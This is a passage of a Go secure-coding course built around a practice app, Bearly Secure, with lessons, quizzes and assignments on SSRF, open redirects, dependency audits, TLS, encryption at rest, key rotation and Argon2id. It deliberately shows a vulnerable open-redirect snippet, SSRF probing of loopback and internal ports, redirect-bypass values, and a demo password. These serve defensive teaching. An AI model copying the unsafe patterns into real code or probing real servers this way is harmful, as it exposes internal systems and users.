The feature is supposed to preview a public hotel image, but the input is really an unrestricted request destination. An attacker can use the tool to make the server fetch its own /health endpoint, probe a private admin service, or contact a cloud metadata address. The preview might then return sensitive information that was never reachable from the attacker's network.

SSRF can also do damage even when the response is hidden or ignored. A forged request can scan internal ports or trigger state-changing actions on a service that trusts the local network. Maybe the attacker isn't trying to read the response, just get your server to take your database offline or delete a file.

Whenever a feature accepts a URL or slug for a server-side request, ask:

Which destinations does the feature actually need?

What can the server reach that the requesting user cannot?

#### Quiz
##### Question 1
Bearly Secure's admin image-preview handler passes the submitted URL to its Go HTTP client and displays part of the response. An administrator submits the app's loopback /health URL and receives the health response. Why is this SSRF even though the route requires an admin session?

1. The server can reach destinations the caller can't. (correct)
2. Loopback responses automatically grant CORS access.
3. JSON responses cause SSRF vulnerabilities.
4. Admin-only routes can't have SSRF vulnerabilities.

##### Question 2
A URL-checking feature returns only reachable or unreachable and never shows the fetched response. Which risk can still make it vulnerable to SSRF?

1. SSRF requires returning the complete response.
2. SSRF requires parsing the response as JSON.
3. It can probe ports or trigger trusted internal services. (correct)
4. Hidden responses turn server requests into CORS requests.

#### Explained
Both answers come straight from one idea in the lesson: SSRF is about the server's network position, not about what the caller can see or do.

Question 1: Why is the admin's loopback /health request SSRF?
Answer: The server can reach destinations the caller can't.

The admin submits a URL, and the server fetches it using its own network position. Loopback (127.0.0.1) only means something from the server's own point of view. From the admin's browser, it points at the admin's own machine. The server is making a request on the attacker's behalf to a place the caller couldn't reach directly. That is the "forged" part of the attack.

The admin session doesn't change this. It only controls who can use the feature. It doesn't limit where the feature can send requests. If an admin account is compromised, or the feature is abused, the same tool can reach internal admin services or cloud metadata endpoints.

Why the other options are wrong:

Loopback responses automatically grant CORS access: CORS is a browser mechanism. This request is server-to-server, so CORS isn't involved.

JSON responses cause SSRF vulnerabilities: The response format has nothing to do with it. The vulnerability is the unrestricted request destination.

Admin-only routes can't have SSRF vulnerabilities: This is false for the reason above. Authentication doesn't restrict the destination.

Question 2: The checker only says reachable or unreachable. Why is it still risky?
Answer: It can probe ports or trigger trusted internal services.

Not seeing the response doesn't make the request harmless. The request still leaves the server and lands somewhere. Two things can go wrong:

Probing: The attacker submits http://10.0.0.5:5432, :6379, and so on. "Reachable" versus "unreachable" tells them which internal hosts and ports are open, so they can map your private network.

Triggering actions: Some internal services trust anything coming from the local network. A forged request to one of them could take a database offline or delete a file, and the attacker never needs to read the reply.

Why the other options are wrong:

SSRF requires returning the complete response and SSRF requires parsing the response as JSON: Both treat reading the response as required. The lesson says SSRF can do damage even when the response is hidden or ignored.

Hidden responses turn server requests into CORS requests: Again, CORS only applies to browsers, and hiding a response doesn't change what kind of request it is.

The takeaway
Ask the two questions from the lesson about any feature that fetches a URL:

Which destinations does it actually need?

What can the server reach that the requesting user can't?

If the server can reach more than the user can, an unrestricted URL input gives the user that extra reach.

### L9: Defending Against SSRF
The safest SSRF defense is to avoid arbitrary destinations. If an app needs images from one provider, accept HTTPS URLs for that exact host and reject everything else.

Better yet, accept image IDs and build the URLs within server code.

Parse and validate the URL before sending a request:

func allowedURL(rawURL string) (*url.URL, bool) {
    parsed, err := url.Parse(rawURL)
    if err != nil || parsed.Scheme != "https" {
        return nil, false
    }
    if parsed.User != nil || parsed.Host != "images.example.com" {
        return nil, false
    }
    return parsed, true
}

Compare the parsed host exactly. That rejects unexpected ports and lookalike hosts such as images.example.com.attacker.test.

The HTTP client needs its own boundaries too. Set request, response-header, and TLS-handshake timeouts so a slow approved host can't hold resources indefinitely. Disable proxy discovery when it is not part of the feature's design.

Redirects need an explicit policy. Go's http.Client follows redirects by default, so an approved URL might redirect to an internal destination. A CheckRedirect function can return http.ErrUseLastResponse, leaving the redirect response unread for the caller to reject.

An exact-host allowlist avoids most DNS ambiguity, but if you truly need arbitrary public hosts, blocking private addresses gets much harder: validate every resolved IPv4 and IPv6 address and ensure the connection uses an address you checked. A separate DNS lookup followed by a normal request doesn't guarantee both operations use the same address, so it doesn't stop DNS rebinding by itself.

Assignment
Bearly Secure's image-preview service can fetch any destination the server can reach. Restrict previews to the exact approved HTTPS host.

Reset the database and start the app.

Log in as Theo (theo@example.com / password123) and use http://localhost:3030/admin/image-preview to fetch http://127.0.0.1:3030/health, then stop the app.

In internal/imagepreview/service.go, make allowedURL accept only URLs with:

the https scheme

no user credentials

the exact host storage.googleapis.com

Return an imagepreview.Error with the message Use an HTTPS URL from an allowed image host. when validation fails.

Give the HTTP client a five-second overall timeout, response-header timeout, and TLS-handshake timeout.

Disable proxy discovery and automatic redirects. Return redirect responses without reading their bodies.

Run and submit the CLI tests from the project root.

### L10: Open Redirects
An open redirect sends a user to a destination supplied by the requester. Unlike SSRF, the server isn't fetching the destination itself. The app is lending its trusted domain to an attacker-controlled redirect.

Imagine a conference site that carries a returnTo value through login and redirects to it afterward:

returnTo := request.FormValue("returnTo")
http.Redirect(responseWriter, request, returnTo, http.StatusFound)

If an attacker puts an external URL in a legitimate conference login link, the victim sees the trusted domain, signs in, and is immediately sent to a phishing site.


Open redirect diagram

A shared helper can return a requested path only when it is explicitly allowlisted:

var allowedPaths = map[string]struct{}{
    "/":        {},
    "/account": {},
    "/schedule": {},
}

func Safe(value string) string {
    if _, allowed := allowedPaths[value]; allowed {
        return value
    }
    return "/"
}

A check such as strings.HasPrefix(value, "/") isn't enough. A scheme-relative URL like //evil.example begins with a slash but still sends the browser to another host. Exact matching also rejects crafted prefixes and internal destinations the flow doesn't need.

Assignment
Bearly Secure already has an exact return-path allowlist, but its login handlers don't use it. Apply the shared redirect policy to every login flow.

In internal/httpserver/auth.go, update safeReturnTo to use returnto.Safe. This applies the shared policy to the password and TOTP handlers.

In internal/auth/passkeys/handler.go, replace both uses of unsafeReturnTo with returnto.Safe, then delete unsafeReturnTo.

Start the app and confirm /login?returnTo=%2Faccount returns to the account page after login while an external returnTo falls back to /.

With Bearly Secure still running, run and submit the CLI tests from the project root.

### L11: Risks of Dependencies
Modern apps depend on code their teams didn't write, and each dependency can bring transitive modules, maintainers, release processes, and new code into your security boundary.

A transitive dependency is a module required by one of your dependencies rather than directly by your app. It can be several levels deep.

An outdated module might have a known vulnerability. A compromised maintainer might publish a malicious release. An unexpected replace directive can redirect a trusted module path to different code. That's a lot of trust for one dependency change.

Go records direct requirements in go.mod and cryptographic checksums for downloaded module versions in go.sum:

require example.com/imagekit v1.4.2

Minimal version selection makes the module graph deterministic for a given go.mod, while go.sum helps detect downloaded content that does not match the expected checksum. Neither mechanism proves the selected code is safe, maintained, or appropriate.

Reproducible module selection and verified checksums do not make the selected code trustworthy.

Before adding a module, inspect its purpose, maintenance, transitive growth, and any replace or exclude directives. Ask whether its capability is worth the extra code and attack surface. Good engineers don't add a dependency to avoid a small amount of straightforward code!

#### Quiz

##### Question 1

A pull request adds an unexpected replace directive that redirects a familiar Go module path to an unfamiliar fork. Which is the clearest reason to block the change pending review?

1. The build may now trust and execute different source code. (correct)
2. Replace directives make direct dependencies transitive.
3. Go refuses to verify any module selected by a replace directive.
4. A replacement always upgrades the module to its newest version.

##### Question 2

Bearly Secure commits go.mod and go.sum. Which security claim about that process is accurate?

1. It prevents the module graph from containing transitive dependencies.
2. It helps reproduce and verify selected module content, but doesn't prove safety. (correct)
3. It automatically upgrades dependencies when fixes are published.
4. Go verifies every selected module as free of vulnerabilities.

##### Question 3

A developer proposes adding an unmaintained module to avoid writing a small amount of straightforward code. Which is the best security review response?

1. Reject it unless its value justifies the added supply-chain risk. (correct)
2. Approve it if no vulnerability advisory exists.
3. Approve it because dependencies are safer than short application code.
4. Approve it as an indirect dependency instead.

#### Explained

Here is why each of those answers is correct:

1. Unexpected replace directive
Answer: The build may now trust and execute different source code.

A replace directive in go.mod tells Go to swap out a module path for a different one (such as a fork or a local directory). If a pull request introduces an unexpected replace pointing to an unfamiliar fork, your build will silently pull in, trust, and execute code from that fork instead of the original module.

2. Committing go.mod and go.sum
Answer: It helps reproduce and verify selected module content, but doesn't prove safety.

go.mod ensures reproducibility by recording your direct requirements so minimal version selection produces the same module graph.

go.sum ensures integrity by storing cryptographic checksums to detect if downloaded module content doesn't match what's expected.

Neither of these mechanisms inspects the code for vulnerabilities, bugs, or malicious behavior—they only ensure you get the exact same code every time.

3. Adding an unmaintained module for straightforward code
Answer: Reject it unless its value justifies the added supply-chain risk.

Every dependency you add expands your security boundary, bringing in new maintainers, release processes, and potential transitive dependencies. If a module is unmaintained and only saves you from writing a small amount of simple code, the added supply-chain risk outweighs the convenience.

### L12: Auditing Dependencies
Go provides separate checks for module integrity, module hygiene, and known vulnerabilities.

go mod verify
go mod tidy -diff
go run golang.org/x/vuln/cmd/govulncheck@latest ./...

go mod verify checks that downloaded module content still matches the recorded hashes.

go mod tidy -diff reports whether the module files, go.mod and go.sum, need any changes. Running it without -diff would also make those changes.

govulncheck compares the application's reachable code with published Go vulnerability data.

A clean report is useful, but it is not proof that the dependencies are safe. An unpublished vulnerability, malicious behavior without an advisory, or risky application code could still be present even if all these checks pass.

When a scan does report a vulnerability, make sure to inspect the affected call path, the fixed version of the dependency, and possible compatibility impact before updating.

Assignment
Verify Bearly Secure's module graph and audit its dependencies without changing the project.

These commands may print go: downloading ... while fetching dependencies. That's normal; wait for each command to finish before interpreting the result.

Run go mod verify. If it succeeds, it should print all modules verified.

Run go mod tidy -diff. There should be no diff; that means the module files are already tidy.

Run the vulnerability scanner and review the report:

go run golang.org/x/vuln/cmd/govulncheck@latest ./...

It should print: No vulnerabilities found.

If everything looks clean, run and submit the CLI tests from the project root.

### L13: Dependency Maintenance
A security check helps only when it runs regularly and someone responds to its results. Continuous integration can enforce the same Go checks on every push and pull request:

name: Go checks

on:
  push:
  pull_request:

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd # v6.0.2
      - uses: actions/setup-go@b7ad1dad31e06c5925ef5d2fc7ad053ef454303e # v7.0.0
        with:
          go-version-file: go.mod
          cache-dependency-path: go.sum
      - run: go test ./...
      - run: go vet ./...
      - run: go run golang.org/x/vuln/cmd/govulncheck@v1.7.0 ./...

This workflow also follows some security best practices by pinning third-party actions to their full commit hashes and granting the minimum permissions necessary (in this case read only). It takes the Go version from your go.mod file and caches dependencies for efficiency.

There are automated update tools like Dependabot that can propose newer modules, but they do not replace review. Treat their pull requests like any other dependency change: inspect the release, run the checks, and verify application behavior.

Assignment
Bearly Secure's Go checks rely on someone remembering to run them. Add a GitHub Actions workflow for pushes and pull requests.

Create .github/workflows/go-checks.yml with push and pull_request triggers and only contents: read permission.

Add a test job on ubuntu-latest.

Pin the actions below to their full commit SHAs and retain the version comments:

actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd # v6.0.2
actions/setup-go@b7ad1dad31e06c5925ef5d2fc7ad053ef454303e # v7.0.0

Configure setup-go with go-version-file: go.mod and cache-dependency-path: go.sum.

Run go test ./..., go vet ./..., and govulncheck pinned to v1.7.0.

If actionlint is available, validate the workflow locally:

actionlint .github/workflows/go-checks.yml

Run and submit the CLI tests from the project root.

## CH9: Secure Transport
### L1: TLS
TLS, short for Transport Layer Security, protects data while it moves between two network endpoints.

The most common place you'll see TLS is HTTPS – Hypertext Transfer Protocol Secure. The "Secure" part is TLS. If you've used the internet today, you've used TLS, whether you knew it or not.

Without TLS, an attacker who can observe the traffic – on the same Wi-Fi network, at an ISP, or at another network hop – can read login credentials, session cookies, and API responses. They can also tamper with requests and responses. TLS is not optional when sensitive data crosses the network.

Click to hide video

What TLS Provides
When HTTP runs over TLS and becomes HTTPS, it gains three core protections:

Confidentiality: Attackers can't read encrypted traffic in transit.

Integrity: Attackers can't modify traffic without detection.

Authentication: Clients can verify the server's identity and confirm that it controls the corresponding private key.

TLS uses several cryptographic tools together. During a certificate-based handshake, digital signatures help authenticate the server. After that, authenticated encryption protects application data from being read or tampered with.

Encryption vs. Digital Signatures
You encrypt a patient's medical records when their contents need to stay secret.

You sign a software update when users need to verify who published it and whether it changed.

A digital signature isn't about keeping the contents of that software secret, it's about proving that:

The software was published by the holder of a particular private key.

The software hasn't been modified since it was signed.

Anyone with the corresponding public key can verify the signature, and verification fails if the software or signature has been tampered with... but remember: a signature doesn't hide the software's contents.

#### Question 1

A customer signs in to Bearly Secure over HTTPS on airport Wi-Fi. Which attack does TLS directly protect against?

1. Reading or tampering with browser-to-server traffic. (Correct)
2. Reading database files after compromising the server.
3. Opening another customer's order through broken authorization.
4. Logging in with the customer's stolen password.

#### Question 2

Bearly Secure signs a software update but doesn't encrypt it. Which statement about the signed update is correct?

1. The signature makes the update readable only by Bearly Secure.
2. The signature hides the update but doesn't detect changes.
3. The signature guarantees the update has no security bugs.
4. It proves the signer and detects changes, but doesn't hide contents. (Correct)

#### Explained
Here is a breakdown of why those choices are correct for each question:

Question 1: Airport Wi-Fi and TLS Protection
Correct Answer: Reading or tampering with browser-to-server traffic.

Why:
TLS (Transport Layer Security) is designed specifically to secure data in transit between two communication endpoints—in this case, your browser and the web server.

Confidentiality: TLS encrypts the traffic crossing the local network (like public airport Wi-Fi) and the internet, preventing anyone sniffing packets from reading passwords, cookies, or payloads.

Integrity: It detects if an attacker attempts to alter the packets mid-flight.

Why the other options are incorrect:
Reading database files after compromising the server: This is an attack on data at rest or on the server itself. TLS only protects data while it is moving across the network.

Opening another customer's order through broken authorization: This is an application-level logic vulnerability (e.g., IDOR/broken access control). The request travels securely over TLS, but the server code fails to verify permissions.

Logging in with the customer's stolen password: If an attacker already has a valid password (stolen from a separate breach or phishing), TLS happily encrypts their malicious login session just like any other connection.

Question 2: Signed vs. Encrypted Software Update
Correct Answer: It proves the signer and detects changes, but doesn't hide contents.

Why:
A digital signature provides two main properties:

Authenticity: Verifies who created or authorized the update (by checking the signature with the signer's public key).

Integrity: Verifies that the file was not modified after it was signed (any change breaks the signature verification).

However, signing does not encrypt. The payload remains in plain view. Anyone who downloads the update can read or inspect it; they just cannot alter it or forge a new version without invalidating the signature.

Why the other options are incorrect:
The signature makes the update readable only by Bearly Secure: Digital signatures do not conceal data. Only encryption restricts readability.

The signature hides the update but doesn't detect changes: This reverses the properties. Signatures detect changes and leave data visible.

The signature guarantees the update has no security bugs: A signature only verifies identity and tampering. It cannot guarantee the underlying code is free of flaws or bugs.

### L2: HTTPS
HTTPS carries ordinary HTTP messages through TLS. Paths, headers, and body content are protected between the TLS endpoints. Some connection metadata, like the destination IP and sometimes the hostname, may remain visible.

TLS at the Proxy
It's super common for production webapps to sit behind a reverse proxy that terminates TLS before traffic reaches the app server. The proxy owns the public HTTPS policy and forwards requests to the app over a trusted private network.


Proxy architecture

The unencrypted hop is safe only when the proxy is the app's sole public entry point and the private network between them is trusted.

Caddy can obtain and renew certificates, redirect HTTP to HTTPS, and forward requests with a small configuration:

tickets.example.com {
  header Strict-Transport-Security "max-age=31536000; includeSubDomains"
  reverse_proxy 127.0.0.1:4000
}

The bare domain activates Caddy's automatic HTTPS. Caddy also sets X-Forwarded-For, X-Forwarded-Proto, and X-Forwarded-Host for the upstream and ignores spoofed incoming values for those headers by default.

Go does not have a global trust proxy switch. Bearly Secure records the exact number of trusted proxy hops in its config so that HTTP features can consistently select forwarded values. A value of 1 is appropriate only when every request reaches the app through exactly one trusted proxy! Direct local development should keep the value at 0.

HSTS
HTTP Strict Transport Security (HSTS) tells browsers, "Hey, this host should be accessed only over HTTPS." It's sent in the Strict-Transport-Security response header and affects future requests after the browser receives it over HTTPS.

Add includeSubDomains only when every subdomain supports HTTPS. Otherwise, HSTS can make HTTP-only subdomains inaccessible.

Assignment
Bearly Secure has no production TLS boundary. Write a Caddy config for prod and add the trusted proxy hop count to the app's config. Keep running the app directly over HTTP locally.

Create a file named Caddyfile in the project root.

Configure a reverse proxy for bearly-secure.example to 127.0.0.1:3030. Use the bare domain so Caddy manages certificates and redirects HTTP to HTTPS.

Set the following header:

Strict-Transport-Security "max-age=31536000; includeSubDomains"

Add the following to .env.example:

```
# Set to 1 only when every request passes through exactly one trusted proxy
TRUST_PROXY_HOPS=0
```

In internal/config/config.go, add TrustedProxyHops to Config and parse TRUST_PROXY_HOPS as a non-negative int with a default of 0. Use the existing parseNonNegativeInteger helper.

Add the hop count to httpserver.Options and pass it from cmd/server/main.go.

If Caddy is installed, validate the configuration:

caddy validate --config Caddyfile

With Bearly Secure still running, run and submit the CLI tests from the project root.

## L3: Certificates and Trust
Encryption isn't helpful if your encrypted connection is with an attacker! In TLS, an X.509 certificate binds a public key to a domain identity. When a browser connects to wikipedia.org, it checks:

wikipedia.org appears in the certificate's Subject Alternative Names

The certificate is currently within its validity period

The certificate chain leads back to a trusted root Certificate Authority (CA)

The server proves it controls the matching private key during the TLS handshake

If any check fails, the browser shows a warning or blocks the connection entirely.

Chain of Trust
Browsers and operating systems maintain root stores containing trusted root CAs. A server's certificate is usually issued by an intermediate CA, which chains back to a trusted root.

A trusted root CA signs an intermediate CA's certificate.

The intermediate CA signs the server's leaf certificate.

The server presents its leaf certificate and required intermediates during the TLS handshake.

A server presents its leaf certificate and the required intermediates so clients can validate the chain without finding additional certificates elsewhere. If the server omits a required intermediate and the client doesn't already have another copy, validation fails even when the leaf certificate is otherwise valid.

Getting and Renewing Certificates
Let's Encrypt issues free certificates through the Automated Certificate Management Environment (ACME) protocol. Certbot is one of the most popular ACME clients.

Public certificates expire, so production servers renew them automatically to prevent outages. If HTTPS terminates at a cloud load balancer or CDN, that infrastructure often handles certificate issuance and renewal for you. If you're running your own VPS or server, you should absolutely set up automated renewal with a cron job or something similar.

### Interview with Boots
Boots
Bearly Secure's certificate matches its hostname and hasn't expired, but a required intermediate is missing.

Explain why browsers reject it, how to fix the deployment, and why users shouldn't bypass the warning.

### Solution 
Boots is expecting you to satisfy the acceptance criteria:

- The student should explain that a browser validates a chain of signatures
from the leaf through any intermediates to a trusted root.
- They should fix the deployment by serving the required intermediate
certificate along with the valid leaf certificate.
- They should reject bypassing the warning because the browser hasn't verified
the server's identity, leaving the user vulnerable to impersonation.

## CH10: Secure Storage
### L1: Encrypting Data at Rest
HTTPS protects data in transit. It does nothing once the data is stored.

If someone steals a database file, uploaded document, or backup, encryption at rest can prevent them from reading it without the key. If you're storing especially sensitive values in a database, like a user's API key or shipping details, consider field-level encryption.

Authenticated Encryption
AES-GCM is a type of authenticated, symmetric encryption. It provides:

Confidentiality: The plaintext becomes unreadable ciphertext.

Integrity: An authentication tag detects changes to the encrypted value.

Click to hide video

The Encrypted Payload
When you encrypt a value with AES-GCM, it produces three pieces that need to stay together:

The ciphertext, which replaces the plaintext

A 12-byte nonce, also called an initialization vector (IV)

A 16-byte authentication tag, which detects tampering

The nonce and authentication tag aren't secrets, so you can just store them alongside the ciphertext. The 32-byte AES-256 key is the secret.

Every encryption that uses the same key needs a unique nonce. Reusing a GCM nonce can destroy both confidentiality and integrity, so generate a fresh one with crypto/rand each time you encrypt:

```
block, err := aes.NewCipher(key[:])
if err != nil {
    return err
}
aead, err := cipher.NewGCM(block)
if err != nil {
    return err
}
nonce := make([]byte, aead.NonceSize())
if _, err := rand.Read(nonce); err != nil {
    return err
}
sealed := aead.Seal(nil, nonce, plaintext, nil)
```

Go's GCM implementation appends the authentication tag to the ciphertext returned by Seal. Decryption reconstructs that sealed value and calls Open, which returns an error if the key, nonce, ciphertext, or tag is wrong.

The helper should accept byte slices instead of strings so it can later protect JSON, database fields, and binary files without changing cryptographic formats.

Assignment
Bearly Secure needs one safe primitive for sensitive stored data. Add reusable AES-256-GCM encryption and decryption.

Create internal/storage/encryption.go with an EncryptedPayload containing Nonce, AuthTag, and Ciphertext byte slices.

Implement Encrypt(plaintext []byte, key [32]byte) (EncryptedPayload, error):

create AES-GCM with the supplied key

generate a fresh 12-byte nonce with crypto/rand

return the ciphertext and 16-byte authentication tag separately

Implement Decrypt(payload EncryptedPayload, key [32]byte) ([]byte, error):

reject payloads without a 12-byte nonce and 16-byte authentication tag

authenticate and decrypt the reconstructed sealed value

return an error when the payload was modified or the key is wrong

Run and submit the CLI tests from the project root.

### L2: Key Management and Rotation
Encrypted data is only as safe as the key used to encrypt it. But a single unversioned key means replacing it makes every value encrypted with the old key unreadable!

Instead, use a keyring. This isn't as complex as it sounds: start with one key and call it version 1 (v1):

DATA_ENCRYPTION_ACTIVE_VERSION=v1
DATA_ENCRYPTION_KEY_V1=<64 hex characters>

Then, whenever you encrypt a value, store its key version with the ciphertext:

Ciphertext	Key Version
0xdeadbeef...	v1
0xfeedface...	v1
...	...
Rotate Without Losing Data
When you need to rotate your key, add a new one and change the active version:

DATA_ENCRYPTION_ACTIVE_VERSION=v2
DATA_ENCRYPTION_KEY_V1=<old key>
DATA_ENCRYPTION_KEY_V2=<new key>

Your application should always decrypt with the version recorded on the payload and encrypt with the current active version. That way, old ciphertext remains readable after rotation.

If a key was compromised, rotate it and re-encrypt live data as soon as you can. This limits future exposure, but it can't protect ciphertext an attacker already copied with the old key.

Losing an encryption key can mean permanently losing the data it protects. Treat rotation, backup recovery, access control, and key retirement as one lifecycle.

TOTP Secrets
A TOTP secret is a long-lived authentication credential. Bearly Secure must decrypt it to verify codes, so hashing isn't an option. The keyring can instead encrypt active and pending secrets at rest.

Bearly Secure already routes TOTP secrets through the keyring and includes a transactional startup migration for existing plaintext records. The keyring's Encrypt and Decrypt methods are still insecure pass-throughs, and the server doesn't require or inject a configured keyring yet.

Assignment
Bearly Secure needs to rotate encryption keys without losing protected data. Complete and activate the versioned keyring so TOTP secrets are encrypted at rest.

Add DATA_ENCRYPTION_ACTIVE_VERSION and DATA_ENCRYPTION_KEY_V1 placeholders to .env.example.

Add the same variables to your local .env, replacing DATA_ENCRYPTION_KEY_V1 with a random 32-byte hex key generated by openssl rand -hex 32.

In internal/storage/keyring.go, update (*Keyring).Encrypt to:

require the configured keyring with the provided requireKeyring helper

get the key for the keyring's active version and reject a missing active key

encrypt the plaintext with the previously implemented Encrypt function

serialize the active key version, nonce, authentication tag, and ciphertext with serializeEncryptedPayload

Update (*Keyring).Decrypt to:

require the configured keyring and deserialize the stored value with deserializeEncryptedPayload

get the key for the version recorded in the payload, not the active version, and reject an unknown version

decrypt and return the plaintext with the existing Decrypt function

In internal/config/config.go, use parseEncryptionKeys instead of parseOptionalEncryptionKeys so missing encryption configuration prevents startup.

In cmd/server/main.go, create the keyring from the parsed configuration and pass it to httpserver.Options.

Start the app. The existing startup migration should encrypt plaintext TOTP secrets before the server accepts requests.

Run and submit the CLI tests from the project root.

### L3: Password KDFs
Passwords should never be stored in plaintext... but even hashing them isn't always enough.

If attackers steal your password hashes, they can test guesses offline on their own hardware with no rate limit. A fast general-purpose hash function like SHA-256 lets them rip through candidates, making SHA-256 a terrible password-storage choice.

Click to hide video

Make Each Guess Expensive
A password key derivation function is designed to be expensive. For example, Argon2id consumes both CPU time and memory, making large batches of offline guesses much more costly.

Go's golang.org/x/crypto/argon2 package exposes the low-level derivation function. Bearly Secure must generate a random salt and derive the key explicitly:
```
salt := make([]byte, 16)
if _, err := rand.Read(salt); err != nil {
    return "", err
}
derivedKey := argon2.IDKey([]byte(password), salt, 2, 19*1024, 1, 32)
```
The provided helpers in internal/auth/passwords/argon2id.go handle the storage format. They encode the algorithm, version, parameters, salt, and derived key into one string, then strictly parse those values during verification. The parser also rejects malformed or excessive parameters before they reach the expensive derivation function.

Handling Legacy Hashes
Suppose your app already has users whose passwords are stored as 64-character SHA-256 hashes. Ruh-roh. Adding an Argon2-only verifier would lock them out!

You'll need to verify both formats during the transition, but create only Argon2id hashes for new or changed passwords:

Exactly 64 hexadecimal characters indicate a legacy SHA-256 hash.

A valid $argon2id$... value carries the salt and parameters needed for Argon2id verification.

Anything else is malformed and must fail closed.

Assignment
Bearly Secure stores passwords with fast SHA-256 hashes. Adopt Argon2id for every new or changed password without breaking existing accounts.

1. In internal/auth/passwords/passwords.go, change Hash to:
    - generate a fresh 16-byte salt with crypto/rand
    - derive a 32-byte Argon2id key using 19 MiB of memory, two iterations, and one lane
    - return the result from the provided encodeArgon2idHash helper, passing an argon2idHash with argon2.Version, the parameters, salt, and derived key
2. Change Verify to:
    - verify legacy SHA-256 hashes with constant-time comparison
    - parse Argon2id hashes with the provided parseArgon2idHash helper and require argon2.Version
    - derive a key using the stored salt and parameters, then compare it with the stored key in constant time
    - reject malformed hashes and wrong passwords
3. Preserve the existing 128-character password limit.

Run and submit the CLI tests from the project root.
 
### L4: Salts
Two people should be allowed to choose the same password, but they should not end up with the same stored hash.

Without a salt, identical passwords produce identical hashes. A database leak would reveal which accounts share a password and let an attacker reuse the same precomputed guesses against every matching row.

Encoded Salts
A salt is random data mixed into one password-hashing operation. It doesn't need to be secret, but it must be unique and unpredictable.

Go's low-level Argon2 package doesn't generate or encode salts for the application. Bearly Secure generates a fresh salt with crypto/rand and stores it inside the encoded Argon2id string:

`$argon2id$v=19$m=19456,t=2,p=1$<salt>$<hash>`

That string contains everything verification needs:
- The Argon2 variant and version
- The cost parameters
- The salt
- The derived password hash

Don't keep one shared salt, treat salts as secrets, or concatenate an ad hoc value into the password. Generate a fresh salt for every hash and keep it with that hash in one well-defined format.

#### Quiz
##### Question 1
Mabel and Pacifica choose the same password, but Bearly Secure stores different Argon2id strings. Why is that expected?

1. Each hash uses a unique random salt. (Correct)
2. Each account uses a secret encryption key.
3. Different hashes prove the passwords were different.
4. Argon2 mixes the account ID into every password.

##### Question 2
Where should Bearly Secure store the random salt used for an Argon2id password hash?

1. Nowhere; the salt should be discarded after hashing.
2. Inside the encoded Argon2id string with its parameters and derived hash. (Correct)
3. In one shared environment variable for every account.
4. In a separate secret database column.

#### Explain

Let's break down both questions and examine why those answers are correct.

Question 1: Why do identical passwords produce different stored hashes?
Answer: Each hash uses a unique random salt.

When you run a password through a hashing algorithm without a salt, the output is deterministic: the exact same input always yields the exact same hash. That means if ten users pick "password123", their stored hashes would all look identical.

To prevent this:

Every time a password is saved or updated, the system generates a fresh, random salt.

The hashing function hashes the password together with that unique salt.

Even though Mabel and Pacifica typed the exact same password, Mabel's password is mixed with Salt A, and Pacifica's is mixed with Salt B.

Because the inputs (password + Salt A) and (password + Salt B) are different, the resulting Argon2id hashes end up completely different.

Question 2: Where should Bearly Secure store the random salt?
Answer: Inside the encoded Argon2id string with its parameters and derived hash.

When the user logs in later, the server must hash their password attempt again using that exact same salt to check if the hashes match. Therefore, the server must keep the salt somewhere accessible.

Key points about salts:

Salts are not secrets: A salt's purpose is uniqueness, not confidentiality. You don't need a secret vault or separate hidden database column for it.

Standard format: Password hashing standards like Argon2 define an encoded string format:

`$argon2id$v=19$m=19456,t=2,p=1$<salt>$<hash>`

This single string bundles everything required to verify a password later: the algorithm version, the cost settings, the salt, and the final hash. Keeping the salt directly in this encoded string keeps your storage simple, self-contained, and standard-compliant.

### L5: Argon2 Parameters
Using Argon2id is great, but its "cost" parameters determine how expensive each password guess actually is, and you need to get them right:

- Memory cost (m) is the amount of memory used by one hash, measured in KiB.
- Time cost (t) is the number of passes over that memory.
- Parallelism (p) is the number of computational lanes.

Higher costs make offline cracking more expensive, but they also consume more resources on your login server. A password policy that's too cheap helps attackers. One that's too expensive can turn a burst of login attempts into a denial-of-service problem.

Define One Policy
Here's an explicit Argon2id policy based on the minimum configuration in the current OWASP Password Storage Cheat Sheet:

```
const (
    memoryKiB   = 19 * 1024
    iterations  = 2
    parallelism = 1
)
```

That's 19 MiB of memory, two iterations, and one degree of parallelism. Real systems should benchmark their authentication workload and choose the strongest policy their hardware and availability requirements can safely support.

Parameters Travel With the Hash
An encoded Argon2id hash records the parameters that created it. Verification reads those stored values, so changing the current policy won't make older hashes unreadable... thank goodness.

The application can compare a stored hash with the current baseline after successful verification. Rehash when the record uses legacy SHA-256 or stale Argon2id parameters, then replace it with a new hash of the already-verified password.

The best time to upgrade is immediately after successful verification, while the application already has the plaintext password.

Assignment
Bearly Secure repeats its Argon2id parameters and never upgrades old hashes. Centralize the policy and upgrade legacy or stale hashes after successful login or MFA recovery.

1. In internal/auth/passwords/passwords.go, define one set of constants for the current Argon2id policy and use it in Hash.
2. Implement NeedsRehash(encodedHash string) bool:
    - return true for a legacy SHA-256 hash
    - return true when a valid Argon2id hash differs from the current version, memory, iteration, parallelism, or derived-key length
    - return false for a current or malformed hash
3. In internal/httpserver/auth.go, rehash and store the password after a successful password login when NeedsRehash returns true.
4. Apply the same upgrade after successful password verification in the MFA recovery flow in internal/httpserver/auth_advanced.go.
5. Do not change a hash when password verification fails.

Run and submit the CLI tests from the project root.


### L6: Encrypted Files
Imagine a payroll service that stores employee tax documents as ordinary files. If an attacker copies its disk, backup, or storage snapshot, they get every document in plaintext.

If you're storing sensitive documents, encrypt them at rest.

Encrypt Before Writing
The safest way to handle the storage sequence is:

Validate the plaintext file while it is still in memory.

Encrypt its bytes with the active key from the keyring.

Serialize the key version, nonce, authentication tag, and ciphertext.

Write only that serialized encrypted payload to storage.

In other words, the plaintext bytes never touch the disk, only memory. Downloads reverse the transform only after the existing authorization or signed-link checks succeed.

Give the encrypted file a random name, like a UUID with an .enc extension. Map that value back to the original filename in the database so the stored path doesn't reveal or trust a user-supplied name.

Archive imports need the same boundary. Validate each entry in memory and encrypt its contents before writing it; never extract a plaintext copy first.

Existing Documents
Changing the write path protects new uploads, but not documents already on disk. Bearly Secure's startup migration sends those files through the same storage transform before accepting requests. Once that transform encrypts documents, the migration updates each stored path and removes the runtime plaintext.

Seed fixtures are course inputs rather than runtime uploads. Keep the sample PDF in data/fixtures and copy that directory into the container so migration can initialize the seeded document without making the fixture look like live plaintext storage.

Assignment
The upload flow, archive imports, authorized downloads, and automatic migration are already wired together. Complete the two byte transforms in internal/uploads/documents.go, then move the sample fixture out of runtime storage.

